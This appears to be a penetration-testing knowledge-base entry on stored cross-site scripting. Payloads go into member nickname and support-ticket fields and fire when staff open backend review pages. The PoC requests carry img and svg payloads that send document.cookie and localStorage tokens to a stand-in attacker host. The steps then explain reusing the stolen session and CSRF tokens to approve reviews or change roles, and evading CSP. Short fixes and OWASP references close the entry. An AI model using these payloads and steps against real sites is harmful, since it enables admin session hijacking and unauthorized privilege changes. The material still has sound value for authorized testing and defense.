---
title: Member Profile Stored XSS to Backend Review (Admin Session Hijacking)
cve: None (implementation flaw)
severity: high
cvss: 8.2
product: In-house backend (customer service/review/risk-control pages)
versions: Any
ports: 80, 443
keywords: stored xss, stored, backend, review, cookie, csrf
entry: Insert <img onerror> into nickname/remarks/tickets
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprinting

- Member-controlled fields are displayed in backend list/detail pages: nickname, real name, remarks, ticket content, deposit receipt filename, agent promotional text.
- Backend pages have no CSP, or the CSP allows inline scripts.

## Prerequisites

- A regular account; knowledge that the backend has manual review actions (withdrawal review, KYC review, ticket replies).

## PoC

```http
### 1) Write the payload into nickname/remarks
POST /api/user/update HTTP/1.1
Content-Type: application/json

{"nickname":"<img src=x onerror=fetch('//attacker/c?'+document.cookie)>"}

### 2) Ticket/message (more likely to be opened by customer service)
POST /api/support/ticket HTTP/1.1

{"title":"<svg onload=fetch('//attacker/c?'+localStorage.token)>","content":"hi"}
```

## Exploitation Steps

1. Write payloads with `onerror`/`onload` into each field in turn, and record which page will display each one.
2. Use your own "backend view" (if a test backend exists) or observe customer service response times to confirm whether the payload was opened.
3. On a hit, steal `document.cookie`, `localStorage.token`, and the CSRF token of the backend page, then use them to hit the "approve review / change role" endpoints.
4. When there is no callback, use DOM-based exfiltration (`new Image().src`) or `fetch` with Referer; when CSP is strict, look for same-origin JSONP/upload endpoints.
5. Evidence: payload field + backend page screenshot/callback log; only target your own review tickets.

## Fixes and Mitigations

- Output encoding (context-aware) + rich-text whitelist; CSP `default-src 'self'` with inline scripts disabled.
- Add `HttpOnly` + `SameSite=Strict` to backend cookies; require secondary verification for sensitive operations.
- Render user content as plain text on review pages.

## References

- OWASP XSS Prevention Cheat Sheet; OWASP WSTG-INPV-02.
